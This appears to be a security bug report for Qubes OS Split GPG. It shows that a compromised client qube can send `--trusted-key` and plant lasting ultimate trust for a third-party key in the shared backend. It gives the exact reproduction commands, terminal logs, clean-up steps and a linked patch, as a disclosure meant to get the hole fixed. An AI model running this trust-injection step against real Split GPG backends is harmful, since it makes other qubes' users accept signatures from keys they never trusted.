### Qubes OS release

R4.3 (qubes-gpg-split 2.0.87, GnuPG 2.4.9)

### Brief summary

A compromised Split GPG client qube can make the backend report any key in its keyring as ultimately trusted to the other qubes that use that backend. The client controls the options it sends, and the backend passes `--trusted-key` on to GnuPG. GnuPG then stores the key as ultimately trusted in the trust database of the backend, and the trust stays there for every later request.

This affects users of classic Split GPG (`qubes.Gpg`) whose backend qube serves two or more client qubes. The attacking client needs only the approvals that any use of Split GPG needs: the dom0 policy prompt or an allow rule, and the access prompt in the backend. The key must already be in the keyring of the backend, and `qubes.Gpg2` is not affected.

I reproduced it between real qubes on Qubes OS 4.3.2 with qubes-gpg-split 2.0.87. One client sent `--trusted-key` with the fingerprint of a third party's key. After that, a second client still got a good signature for that key, but with `TRUST_ULTIMATE` instead of `TRUST_UNDEFINED`.

### Steps to reproduce

1. In a backend qube `vault`, create a key and import the public key of a third party without setting its trust.
2. In dom0, allow two clients: `qubes.Gpg * client-a @default allow target=vault` and the same line for `client-b`. Approve both clients in the access prompt of the backend. My test approved them in advance.
3. In `client-b`, verify a file signed with the third party's key: `qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc`. It prints `TRUST_UNDEFINED`.
4. In `client-a`: `qubes-gpg-client --trusted-key <third-party-fpr> -k`
5. In `client-b`, run step 3 again.

### Expected behavior

`TRUST_UNDEFINED` in step 5, as in step 3.

### Actual behavior

`TRUST_ULTIMATE` in step 5. From the run with the shipped 2.0.87:

```
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_UNDEFINED 0 pgp
$ [client A] qubes-gpg-client --trusted-key 4235EAD2B9603E826202F6EC69352036C6DF41CB -k >/dev/null; echo $?
gpg: key 69352036C6DF41CB marked as ultimately trusted
...
exit 0
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
```

### Additional information

The trust survives `gpg --update-trustdb` and `gpg --check-trustdb` in the backend. Also, `gpg --export-ownertrust` doesn't list the key. Resetting its ownertrust in the backend removes it, for example `echo <fpr>:2: | gpg --import-ownertrust`.

The option was allowed for sops ([d1b3dff](https://github.com/QubesOS/qubes-app-linux-split-gpg/commit/d1b3dff05187cb2b895d4103079f6070717df1a1), "Whitelist opts to get mozilla/sops compatibility"), which gets it through `qubes-gpg-client-wrapper`. In my test, after sops 3.13.3 encrypted and decrypted through the wrapper, the backend also treated the third-party key as ultimately trusted. A build of main ([7cf7339](https://github.com/QubesOS/qubes-app-linux-split-gpg/commit/7cf73390709f547cfa5065d74b3c7849183d10ae)) behaves the same.

A tested patch removes `--trusted-key` from the allowed options, and the wrapper sends `--always-trust` in its place: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/4d2d04ed392a8d3df8d9d85b4969076a5cfca147/proofs/QubesOS__qubes-app-linux-split-gpg__trusted-key/patch/0001-Disallow-trusted-key.patch. With it, the backend refuses the option, also from an unpatched client. sops 3.13.3 still encrypts and decrypts through the wrapper without leaving trust behind. Test record: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/4d2d04ed392a8d3df8d9d85b4969076a5cfca147/proofs/QubesOS__qubes-app-linux-split-gpg__trusted-key/README.md

<details><summary>The shipped 2.0.87: reproduction, clean-up attempts, and a sops run on a fresh keyring</summary>

```text
### 1. fresh backend keyring (own key + third party's public key, no trust set)
gpg: Total number processed: 1
gpg:               imported: 1
pub:u:u:
uid:u::Vault Owner <vault@e2e.test>
pub:-:-:
uid:-::Third Party <third@e2e.test>
own key: 32624BE76595FCBAF1D99A0D1294A75BEE9CC384   third party key: 4235EAD2B9603E826202F6EC69352036C6DF41CB

### 2. client B verifies the third party's signature
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_UNDEFINED 0 pgp
(exit 0)

### 3. client A sends --trusted-key with a key listing
$ [client A] qubes-gpg-client --trusted-key 4235EAD2B9603E826202F6EC69352036C6DF41CB -k >/dev/null; echo $?
gpg: key 69352036C6DF41CB marked as ultimately trusted
gpg: checking the trustdb
gpg: marginals needed: 3  completes needed: 1  trust model: pgp
gpg: depth: 0  valid:   2  signed:   0  trust: 0-, 0q, 0n, 0m, 0f, 2u
exit 0

### 4. client B verifies the same signature again
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
(exit 0)
$ [vault] gpg --with-colons --list-keys 4235EAD2B9603E826202F6EC69352036C6DF41CB | grep ^pub   (field 2 = validity, field 9 = ownertrust)
pub:u:255:22:69352036C6DF41CB:1797066199:::u:::scESC:::::ed25519:::0:
$ [vault] gpg --export-ownertrust | grep -v '^#'
32624BE76595FCBAF1D99A0D1294A75BEE9CC384:6:
[... section 5 left out: the output of the trust self-check scripts. <selfcheck> in section 6 stands for selfcheck.sh in the test record, which prints the fingerprint of the planted key ...]
### 6. clean-up attempts in the backend
$ gpg --batch --update-trustdb
gpg: marginals needed: 3  completes needed: 1  trust model: pgp
gpg: depth: 0  valid:   2  signed:   0  trust: 0-, 0q, 0n, 0m, 0f, 2u
exit 0
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
(exit 0)
$ gpg --batch --check-trustdb
gpg: no need for a trustdb check
exit 0
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
(exit 0)
$ <selfcheck> | sed "s/$/:2:/" | gpg --batch --import-ownertrust
gpg: changing ownertrust from 6 to 2
exit 0
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_UNDEFINED 0 pgp
(exit 0)
[...]
### 7. regression: normal use through split-gpg (fresh backend keyring)
--- sign in A, verify in A
sign exit 0
[GNUPG:] GOODSIG 5972C54B0C89DE95 Vault Owner <vault@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
--- encrypt to own key, decrypt
encrypt exit 0
secret text
decrypt exit 0
--- git commit -S / verify-commit through qubes-gpg-client-wrapper
commit -S exit 0
gpg: Good signature from "Vault Owner <vault@e2e.test>" [ultimate]
verify-commit exit 0
--- sops 3.13.3 through the wrapper, recipients: own key + third party key (not trusted)
sops encrypt exit 0
2
password: <redacted>
sops decrypt exit 0

### 8. after the sops run: did the backend keep trust in the third party key?
$ [client B] qubes-gpg-client --status-fd 1 --verify < signed-by-third-party.asc | grep -E 'GOODSIG|TRUST_'
[GNUPG:] GOODSIG 69352036C6DF41CB Third Party <third@e2e.test>
[GNUPG:] TRUST_ULTIMATE 0 pgp
(exit 0)
```

Full log: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/4d2d04ed392a8d3df8d9d85b4969076a5cfca147/proofs/QubesOS__qubes-app-linux-split-gpg__trusted-key/phase-shipped.log

</details>

Models used: finding by unknown, verification by Gemini 4 Carbon, review by GPT 6.3 Astra, Gemini 4 Neon and Gemini 4 Carbon, text by Claude Opus 5.5.

Written with AI assistance.
